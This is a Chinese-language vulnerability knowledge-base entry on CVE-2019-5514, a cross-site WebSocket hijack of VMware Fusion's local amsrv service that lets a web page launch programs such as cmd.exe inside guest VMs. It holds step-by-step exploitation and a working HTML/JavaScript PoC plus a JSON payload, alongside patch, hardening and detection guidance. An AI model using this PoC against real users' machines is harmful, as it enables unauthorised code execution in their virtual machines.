---
id: web-generic-websocket-vmware-fusion-amsrv-launchguestapp-guest-rce
title: VMware Fusion amsrv 本地 WebSocket 无鉴权跨站访问：menu.refresh 枚举 VM，menu.selectIndex/menu.onAction(launchGuestApp) 在 guest 内启动任意应用（CVE-2019-5514）
type: scenario
domain: web
path: web/generic/websocket
technique: vmware-fusion-amsrv-websocket-launchguestapp-guest-rce
tags:
- web
- websocket
- cswsh
- origin-validation
- localhost
- message-injection
- vmware-fusion
- amsrv
- electron
- guest-rce
- rce
- cve-2019-5514
cve:
- CVE-2019-5514
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
affected_versions: VMware Fusion 11
verification:
  verified_by: V1341
  verified_at: '2026-12-17T01:37:04+08:00'
  notes: 已对照原文全文与图片核对：amsrv 8698/端口顺延、app.asar 代码、menu.refresh/menu.onAction launchGuestApp/selectIndex PoC、VMSA-2019-0005 token 修复均与原文一致；affected_versions=VMware Fusion 11 见原文标题
url: /docs/web/generic/websocket/web-generic-websocket-vmware-fusion-amsrv-launchguestapp-guest-rce/
draft: false
kb_aliases:
- CVE-2019-5514
- VMware Fusion amsrv WebSocket
- VMware Fusion Applications Menu WebSocket
- ws://localhost:8698/ws
- launchGuestApp
- menu.onAction
- menu.refresh
- menu.selectIndex
- VMware Fusion guest RCE
- amsrv 8698
---

## 一句话结论

VMware Fusion 的应用菜单服务 `amsrv` 在 127.0.0.1:8698 上提供无鉴权、不校验 Origin 的 WebSocket `/ws`；受害者浏览器访问攻击者网页时，页面脚本可跨站连上该 WebSocket，先用 `menu.refresh` 拿到 VM 列表与索引，再发 `menu.onAction`（`action: "launchGuestApp:"` + `selectedIndex` + `representedObject`）让 Fusion 在对应 guest VM 内启动任意程序（如 cmd.exe），在装有 VMware Tools 的 guest 里获得代码执行。

## 原理

- **服务来源**：Fusion 的 Applications Menu（Electron 应用，位于 `.../VMware Fusion Applications Menu.app/Contents/Resources/app.asar`）启动时会用 `child_process.spawn` 拉起 `amsrv -D -p 8698`；它先用 `lsof -i :<port> | wc -l` 从 8698 起找空闲端口（vmrest 默认端口是 8697），被占则顺延。`amsrv` 同时提供 WebSocket `ws://localhost:<port>/ws` 与内部 REST API `http://localhost:<port>/api/internal/vms`。
- **跨站可达**：WebSocket 握手是一个带 `Origin` 头的 HTTP GET，不受同源策略/CORS 限制；`amsrv` 既不校验 `Origin` 也不要求握手 token，因此任意网页的 JS 都能 `new WebSocket("ws://127.0.0.1:8698/ws")` 连上本机服务并双向收发消息（跨站 WebSocket 劫持）。
- **消息协议**：WebSocket 上传输 JSON，按 `name` 字段分发。二进制中可见的 name 有 `menu.update`、`menu.show`、`menu.updateHotKey`、`menu.onAction`、`menu.refresh`、`menu.settings`、`menu.selectIndex`、`menu.didClose`。
- **信息泄露**：发送 `{"name":"menu.refresh"}` 会收到 `key: "menu.update"` 的回复，`value.vmList` 列出每台 VM 的 `name` 与 `cachePath`（如 `/Users/<user>/VM/xxx.vmwarevm/startMenu.plist`），`value.menu` 还带 `pinnedApps`/`frequentlyUsedApps` 等；vmList 的顺序就是该 VM 的 `selectedIndex`。
- **启动 guest 应用**：`menu.onAction` 的 `userInfo.action` 为 `launchGuestApp:` 时，Fusion 通过 VMware Tools 在指定 guest 内启动 `userInfo.representedObject` 指定的程序（原文 PoC 为 `cmd.exe`）。目标 VM 可用 `vmUUID` 指定（即 VM 的 `bios.uuid`），也可先发 `menu.selectIndex`（`userInfo.selectedIndex`）选中，或直接在 `menu.onAction` 里带 `selectedIndex`（原文验证可行）。
- **为什么是代码执行**：`launchGuestApp:` 在 guest 的登录用户会话里启动进程，原文的 PoC 启动 `cmd.exe`，等于在 guest 内获得命令执行。原文还提到：若 VM 挂起或关机，该命令会在 VM 下次运行、用户登录甚至锁屏解锁后自动执行；另外去掉 `object` 与 `vmUUID` 字段后，消息在后续使用 VM 时仍可能被执行并留下状态（原文未解释该行为，属观察结果）。
- **更大控制面**：原文指出知道 vmUUID 后可以经 WebSocket 对 VM 做任何操作（创建/删除快照、开启/删除 VM 等），但未逐一给出消息格式。

## 触发条件

- 受害者为 macOS 主机且运行 VMware Fusion，`amsrv` 正在监听 127.0.0.1:8698（端口被占时顺延到更高端口）。
- `amsrv` 未打修复补丁（未启用 token 校验），也不校验 Origin。
- 目标 guest 已安装 VMware Tools；VM 处于运行中，或将在下次启动/用户登录时执行。
- 受害者用浏览器访问攻击者可控的网页，页面脚本直接连 `ws://127.0.0.1:8698/ws`。

## 利用步骤

1. 攻击页建立 `new WebSocket("ws://127.0.0.1:8698/ws")`；8698 不通时可按顺延规则尝试相邻端口。
2. `onopen` 发送 `{"name":"menu.refresh"}`；`onmessage` 中解析 `value.vmList`，得到 VM 名称列表（顺序即 `selectedIndex`）。
3. 对目标 VM（如名称含 "Win" 的 Windows guest）发送 `menu.onAction`：`userInfo.action = "launchGuestApp:"`、`userInfo.selectedIndex = i`、`userInfo.representedObject = "cmd.exe"`；也可先发 `menu.selectIndex` 选定 VM，或用 `vmUUID`（VM 的 `bios.uuid`）代替索引。
4. guest 内启动 cmd.exe（若 VM 挂起或关机，则在下次运行、用户登录或解锁时执行），攻击者由此在 guest 内执行命令。
5. 若已知 vmUUID，还可继续用其他 menu 消息对 VM 做快照/电源/删除等操作。

## PoC

```html
<script>
ws = new WebSocket("ws://127.0.0.1:8698/ws");
ws.onopen = function() {
  // 枚举 VM 列表（返回 value.vmList，含名称与索引顺序）
  ws.send(JSON.stringify({"name": "menu.refresh"}));
};
ws.onmessage = function(data) {
  var j_son = JSON.parse(data.data);
  var vmlist = j_son.value.vmList;
  for (var i = 0; i < vmlist.length; i++) {
    // 用 selectedIndex 指定目标 VM，在 guest 内启动 cmd.exe
    const payload = {
      "name": "menu.onAction",
      "userInfo": {
        "action": "launchGuestApp:",
        "selectedIndex": i,
        "representedObject": "cmd.exe"
      }
    };
    if (vmlist[i].name.includes("Win") || vmlist[i].name.includes("win")) {
      ws.send(JSON.stringify(payload));
    }
  }
  ws.close();
};
</script>
```

按 vmUUID 的原始形态（需已知 VM 的 `bios.uuid`）：

```json
{
  "name": "menu.onAction",
  "object": "11 22 33 44 55 66 77 88-99 aa bb cc dd ee ff 00",
  "userInfo": {
    "action": "launchGuestApp:",
    "vmUUID": "11 22 33 44 55 66 77 88-99 aa bb cc dd ee ff 00",
    "representedObject": "cmd.exe"
  }
}
```

原文未在本库环境复跑。

## 变体与关联

- **索引代替 vmUUID**：`menu.refresh` 返回的 vmList 顺序即 `selectedIndex`；`menu.onAction` 可直接带 `selectedIndex`，也可先发 `{"name":"menu.selectIndex","userInfo":{"selectedIndex":"3"}}`。
- **其他菜单消息**：`menu.show`、`menu.update`、`menu.updateHotKey`、`menu.settings`、`menu.didClose` 等同样可经 WebSocket 调用；掌握 vmUUID 后可做快照创建/删除、开关 VM 等（原文未逐一验证）。
- **REST 面**：同端口 `http://localhost:8698/api/internal/vms` 无鉴权返回 VM 列表（id/path/cachePath/powerState），见 [[web-generic-cors-vmware-fusion-amsrv-local-api-info-leak]]。
- **同型案例**：本地 Electron/Node 服务无 Origin 校验被跨站连接并消息注入，见 [[web-generic-websocket-browser-tools-mcp-cswsh-osascript-rce]]、[[web-generic-websocket-vite-invoke-fetchmodule-file-read]]；CSWSH 通用原理见 [[web-generic-websocket-cswsh-cookie-handshake-message-exfil]]。
- **修复后**：VMSA-2019-0005 给 amsrv 增加 token 认证（每次启动随机生成、Base64 编码，拼在 `ws://localhost:<port>/ws?token=<token>` 与 REST 请求的 `?token=<token>` 上）；网页拿不到 token 即无法连接，除非已在宿主机上取得代码执行。

## 检测与防御

- **升级**：按 VMSA-2019-0005 升级 VMware Fusion，确认 `amsrv` 已启用 token 校验（ws 与 REST 请求都带 `?token=`）。
- **加固**：amsrv 仅监听 127.0.0.1；在握手阶段校验 Origin 白名单（只允许自身 Electron 客户端），并使用不可预测的握手 token。
- **检测**：监控本机 8698 及顺延端口上的 WebSocket 连接来源（正常只有 Applications Menu 的 Electron 客户端）；关注非 Fusion 进程发起 `/ws` 握手、短时间内的 `menu.refresh` → `menu.onAction` 序列；guest 内出现由 VMware Tools 启动的非预期 `cmd.exe`/应用进程，或 VM 快照、电源状态异常变更。
- **响应**：升级 Fusion；检查 guest 内启动项与进程；审计 VM 快照与配置变更。
